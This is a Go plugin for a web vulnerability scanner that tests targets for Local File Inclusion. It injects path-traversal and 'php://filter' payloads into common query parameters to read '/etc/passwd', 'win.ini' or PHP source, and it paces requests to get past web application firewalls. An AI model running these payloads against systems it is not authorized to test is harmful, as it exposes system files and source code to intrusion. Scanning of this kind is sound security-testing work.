package plugins

import (
	"DORM/models"
	"fmt"
	"net/url"
	"strings"
)

// 13. LFI (V2.1 - SMART GUESSING)
type LFIPlugin struct{}

func (p *LFIPlugin) Name() string { return "LFI (Local File Inclusion - Smart)" }

func (p *LFIPlugin) Run(rc *models.RunContext, target models.ScanTarget) *models.Vulnerability {
	if !isWebPort(target.Port) {
		return nil
	}

	client := rc.Client()
	baseURL := getURL(target, "")

	endpoints := []string{
		"/", "/index.php", "/main.php", "/home.php", "/view.php",
		"/preview.php", "/loader.php", "/include.php", "/content.php",
	}

	params := []string{"page", "file", "view", "include", "doc", "path", "load", "content", "lang"}

	payloads := []string{
		"/etc/passwd",
		"../../../../../../../../etc/passwd",
		"....//....//....//....//etc/passwd",
		"c:\\windows\\win.ini",
		"php://filter/convert.base64-encode/resource=index.php",
	}

	// Dynamically load LFI-Jhaddix.txt wordlist if available
	filePayloads := loadWordlistFile("LFI-Jhaddix.txt")
	payloads = append(payloads, filePayloads...)

	// Deduplicate payloads
	uniquePayloads := make(map[string]bool)
	var finalPayloads []string
	for _, p := range payloads {
		if !uniquePayloads[p] {
			uniquePayloads[p] = true
			finalPayloads = append(finalPayloads, p)
		}
	}
	payloads = finalPayloads

	// Every request is one job; rc.First runs them on the run's workers
	// (one at a time with a WAF Bypass delay) and keeps the first finding
	// in this order. The spider's pages come first: they are real and take
	// these parameters. Then the guessed paths the target really serves,
	// the short curated payloads on every path and parameter before the
	// long wordlist: a slow target may not finish the grid, and in the old
	// order (path, parameter, then all ~930 payloads) the time limit ran
	// out on the first path's first parameters.
	type lfiJob struct {
		url, param, payload string
		spider              bool
	}
	var jobs []lfiJob
	if existing, ok := models.SharedData.Load("endpoints_" + target.IP); ok {
		for _, payload := range payloads {
			for _, ep := range existing.([]models.Endpoint) {
				if ep.Method != "GET" || len(ep.Params) == 0 {
					continue
				}
				parsedUrl, err := url.Parse(ep.URL)
				if err != nil {
					continue
				}
				for _, param := range ep.Params {
					u := *parsedUrl
					q := u.Query()
					q.Set(param, payload)
					u.RawQuery = q.Encode()
					jobs = append(jobs, lfiJob{url: u.String(), param: param, payload: payload, spider: true})
				}
			}
		}
	}
	endpoints = models.LiveEndpoints(rc, client, target, endpoints)
	for _, payload := range payloads {
		for _, ep := range endpoints {
			for _, param := range params {
				jobs = append(jobs, lfiJob{url: fmt.Sprintf("%s%s?%s=%s", baseURL, ep, param, payload), param: param, payload: payload})
			}
		}
	}

	return rc.First(len(jobs), func(i int) *models.Vulnerability {
		j := jobs[i]
		resp, err := client.Get(j.url)
		if err != nil {
			return nil
		}
		// The whole page: one Read returns what the first packets held, and an
		// included file sits wherever the template echoes it.
		content := models.ReadBody(resp, 65536)

		if !strings.Contains(content, "root:x:0:0") && !strings.Contains(content, "[fonts]") && !strings.Contains(content, "PD9waH") {
			return nil
		}
		if j.spider {
			return &models.Vulnerability{
				Target:      target,
				Name:        "Local File Inclusion (Spider-Discovered)",
				Severity:    "CRITICAL",
				CVSS:        8.5,
				Description: fmt.Sprintf("Critical system file read successfully on parameter discovered by Spider.\nURL: %s\nParameter: %s\nPayload: %s", j.url, j.param, j.payload),
				Solution:    "Restrict file paths using a whitelist or disable dynamic file inclusion.",
				Reference:   "OWASP LFI",
			}
		}
		return &models.Vulnerability{
			Target:      target,
			Name:        "Local File Inclusion (LFI)",
			Severity:    "CRITICAL",
			CVSS:        8.5,
			Description: fmt.Sprintf("Critical system file read successfully.\nURL: %s\nPayload: %s", j.url, j.payload),
			Solution:    "Restrict file paths using a whitelist or disable dynamic file inclusion.",
			Reference:   "OWASP LFI",
		}
	})
}
